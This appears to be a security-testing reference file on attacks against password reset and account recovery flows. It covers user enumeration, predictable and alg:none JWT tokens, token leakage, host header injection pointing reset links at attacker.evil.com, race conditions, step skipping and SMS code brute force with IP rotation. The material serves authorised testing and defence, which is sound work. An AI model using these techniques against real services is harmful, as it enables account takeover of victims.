---
name: password-reset-flow-attacks
aliases: ["password-reset-flow-attacks"]
category: vulnerabilities
description: Password reset and account recovery flow attacks — reset token analysis, host header injection, race conditions, enumeration via timing, and multi-step recovery bypass
depends_on: []
---

# Password Reset & Account Recovery Flow Attacks

Password reset is the most security-critical flow in any authentication system — and often the least tested. It's a multi-step state machine where every transition, every token, and every side channel is attack surface. A bug here grants full account takeover without any credentials.

## The Password Reset State Machine

```
STEP 1: Request Reset
  Input: email/username/phone
  Action: generate reset token, store it, send link
  Attack: enumeration (valid vs invalid user), rate limiting bypass

STEP 2: Receive Token
  Channel: email, SMS, push notification
  Attack: token prediction, token leakage (Referer, analytics, CDN logs)

STEP 3: Submit Token + New Password
  Input: token + new password
  Action: validate token, update password
  Attack: token brute force, race condition, token reuse

POST-RESET: Session Management
  Action: log out all sessions? issue new session?
  Attack: session persistence after reset, old token validity
```

## Attack Classes

### 1. User Enumeration via Reset Flow

**Response differentiation**:
```
Email: "existing.user@example.com"  → "Reset link sent!"
Email: "nonexistent@example.com"    → "Reset link sent!"  (same message? check timing)
                                     → "User not found"    (direct enumeration)
```

**Timing-based enumeration**:
```
Request for existing user:    200ms (hashes token, sends email)
Request for nonexistent user: 50ms  (returns immediately)
→ Time difference reveals valid users
```

**Side-channel enumeration**:
- Check if an email arrives (confirms account exists)
- Check reset page title/content for user-specific info
- Check if "security question" prompt appears (reveals user has security questions set)
- Check cookie set on reset request (presence/absence per user state)

### 2. Reset Token Analysis

**Token generation flaws**:
```python
# VULNERABLE: predictable token
token = md5(username + str(timestamp))  # Attacker can calculate

# VULNERABLE: time-based token
token = str(int(time.time() / 60))  # Changes every minute, predictable

# VULNERABLE: sequential token
token = str(reset_count)  # 10001, 10002, 10003...

# SAFE: crypto-random token
token = secrets.token_urlsafe(32)
```

**Token testing methodology**:
1. Request multiple resets for your own account
2. Analyze the token format: length, character set, entropy
3. Test if token is encoded ID or email: base64 decode, hex decode
4. Test if token components are guessable: timestamp, user ID, email hash
5. Request reset for yourself and another test account simultaneously — similar tokens?

**JWT as reset tokens**:
```
token = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOjEyMywiZXhwIjoxNjEyMzQ1Njc4fQ."
Base64 decode: {"alg":"none","typ":"JWT"}{"userId":123,"exp":1612345678}
→ None algorithm! Change userId → attacker's reset link works for any account
```

### 3. Token Leakage Vectors

**Referer header leakage**:
```
Reset page loads: <img src="https://evil.com/collect">
→ Referer header: https://app.example.com/reset?token=abc123...
→ Attacker gets full reset URL with token
```

**Third-party analytics/scripts**:
```
Reset page includes: Google Analytics, Intercom, Hotjar, etc.
→ These scripts execute on the reset page
→ URL (with token) sent to third-party analytics servers
```

**CDN / proxy logging**:
```
Reset URL: https://app.example.com/reset?token=abc123
→ Request passes through CDN (Cloudflare, CloudFront)
→ CDN logs the full URL (including token in query string)
→ Token stored in CDN logs accessible to support/ops teams
```

**Email client preview**:
```
Reset email contains: https://app.example.com/reset?token=abc123
→ Email client pre-fetches URL for link preview
→ Token consumed before user clicks the link
→ Or: preview generates a HEAD/GET that invalidates the token server-side
```

### 4. Host Header Injection in Reset Emails

```http
POST /api/reset HTTP/1.1
Host: app.example.com
Content-Type: application/json

{"email": "victim@example.com"}
```

If the server uses Host header to construct the reset URL:
```python
# VULNERABLE
reset_url = f"https://{request.host}/reset?token={token}"
send_email(user.email, f"Reset your password: {reset_url}")
```

```http
POST /api/reset HTTP/1.1
Host: attacker.evil.com     ← Attacker controls the Host header
{"email": "victim@example.com"}
```

Victim receives: `Reset your password: https://attacker.evil.com/reset?token=REAL_TOKEN`

Victim clicks link → their browser sends GET request to attacker.evil.com → attacker's server captures the REAL token from the URL → attacker resets victim's password.

**Also test**: `X-Forwarded-Host`, `X-Forwarded-For`, `X-Original-URL`, `Forwarded`, `X-Rewrite-URL` headers.

### 5. Race Condition on Reset

**Double-use race**:
```
1. Attacker initiates password reset for victim → receives valid token
2. Victim initiates password reset → receives different valid token
3. Attacker sends both tokens in parallel requests:
   Request A: POST /reset token=ATTACKER_TOKEN password=attackerpass
   Request B: POST /reset token=VICTIM_TOKEN password=attackerpass
4. If TOCTOU: Request A validates ATTACKER_TOKEN, race with Request B using VICTIM_TOKEN
```

**Consumption race**:
```
POST /reset with token A (sets new password)  → token A still being validated
POST /reset with token A (sets new password)  → races with first request
→ Both succeed? Token consumed once but both requests pass
```

### 6. Token Not Invalidated After Use

```python
# VULNERABLE
def reset_password(token, new_password):
    user = get_user_by_token(token)  # Look up but don't invalidate
    user.set_password(new_password)
    user.save()  # Token still valid!
```

**Test**:
1. Request password reset → receive token
2. Use token to change password → success
3. Use SAME token again to change password → ???
4. If the second attempt succeeds → token reuse vulnerability

### 7. Token Not Invalidated After Password Change

```
1. User A changes password normally (not via reset)
2. Old reset tokens (sent before password change) should be invalidated
3. Test: old reset token still works after password change?
```

### 8. Token Not Scoped to User

```python
# VULNERABLE: token not bound to specific user
def reset_password(token, new_password):
    user_id = get_user_id_by_token(token)
    # Attack: intercept another user's reset flow, swap token to attack victim
```

**Cross-account reset**:
```
1. Attacker requests reset for OWN account → receives token A
2. Attacker requests reset for OWN account → receives token B
3. Attacker uses token A with victim's email in the request:
   POST /reset {"email": "victim@example.com", "token": "TOKEN_A", "password": "newpass"}
4. If token isn't scoped to a specific user → victim's password changed
```

### 9. Reset Flow Step Skipping

Multi-step reset flows:
```
Step 1: Enter email → receive token
Step 2: Enter token → verify
Step 3: Enter new password → reset complete
```

**Skip attacks**:
- Call Step 3 endpoint directly without completing Steps 1-2
- Call Step 2 with an empty/invalid token but with `verified: true` in request body
- Replay a Step 3 request from a previous successful reset for your account, but change the user ID

### 10. SMS/Phone Reset Specific Attacks

**SMS pumping / toll fraud**:
```
Repeated reset requests to premium-rate phone number → financial loss
```

**SMS interception**:
```
Reset code sent via SMS → SIM swap, SS7 attack, voicemail access
```

**SMS code brute force** (4-6 digit codes):
```
POST /verify-sms code=0000
POST /verify-sms code=0001
...
→ 6-digit code = 1M possibilities, but rate limiting often per-IP or per-session
→ Bypass rate limiting: rotate IPs, use multiple sessions, distributed brute force
```

## Testing Methodology

### Phase 1: Flow Mapping

Map the complete reset flow:
- [ ] All endpoints involved (request, verify, reset, post-reset)
- [ ] All parameters per endpoint
- [ ] All channels (email, SMS, push, security questions)
- [ ] All response codes and messages per input state

### Phase 2: Enumeration Testing

- [ ] Valid email vs invalid email response difference
- [ ] Timing difference valid vs invalid
- [ ] Side channels (security questions, cookies, email received)

### Phase 3: Token Analysis

- [ ] Token format and entropy
- [ ] Token predictability (generate multiple tokens, analyze)
- [ ] Token lifetime (how long until expiry?)
- [ ] Token not invalidated after use
- [ ] Token not invalidated after password change
- [ ] Token not scoped to user

### Phase 4: Token Leakage Testing

- [ ] Referer header leakage (third-party resources on reset page)
- [ ] Token in URL query string (logged by CDN/proxy)
- [ ] Email pre-fetch (does HEAD/OPTIONS to reset URL invalidate token?)
- [ ] Analytics/third-party scripts on reset page

### Phase 5: Host Header Injection

- [ ] Host header in reset URL construction
- [ ] X-Forwarded-Host, Forwarded, X-Rewrite-URL headers
- [ ] Origin header influencing reset URL

### Phase 6: Race Conditions

- [ ] Double-use of same token (parallel requests)
- [ ] Token consumption vs password update race
- [ ] Multiple parallel reset requests for same user

### Phase 7: Flow Manipulation

- [ ] Step skipping
- [ ] Parameter pollution across steps
- [ ] Reset flow completion with missing prerequisites

## Validation

- **Enumeration confirmed**: Valid/invalid users distinguishable via reset flow
- **Token prediction**: Token format allows prediction of other users' reset tokens
- **Host header injection**: Victim clicks attacker-domain reset link with real token
- **Token reuse**: Same token works multiple times
- **Cross-account**: Token from one account resets another
- **Race condition**: Parallel token use changes password twice

## Impact

- Account takeover without any credentials
- Full access to victim's account, data, and permissions
- Bypass of 2FA (password reset typically doesn't require second factor)
- Lateral movement (reset admin → reset other users)
- Persistent access (attacker sets new password, victim locked out)

## Pro Tips

1. The email-to-reset-page transition is the most vulnerable boundary — test Referer, Host header, and analytics leakage here
2. Request 10 resets in a row for the same account — if tokens follow a pattern, you have a prediction window
3. Try the same reset token across different user IDs — token scoping is frequently missed
4. Check if reset token is in the query string vs path — query strings hit CDN/proxy logs, paths don't
5. Host header injection in password reset emails is one of the highest-impact findings in bug bounty — always test it
6. Multi-step flows have the most bugs — each step transition is a potential bypass point
7. After resetting your password, check if the app forces re-login on all other devices — if not, attacker with stolen session token retains access
8. Password reset often bypasses 2FA entirely — a reset token IS a 2FA bypass
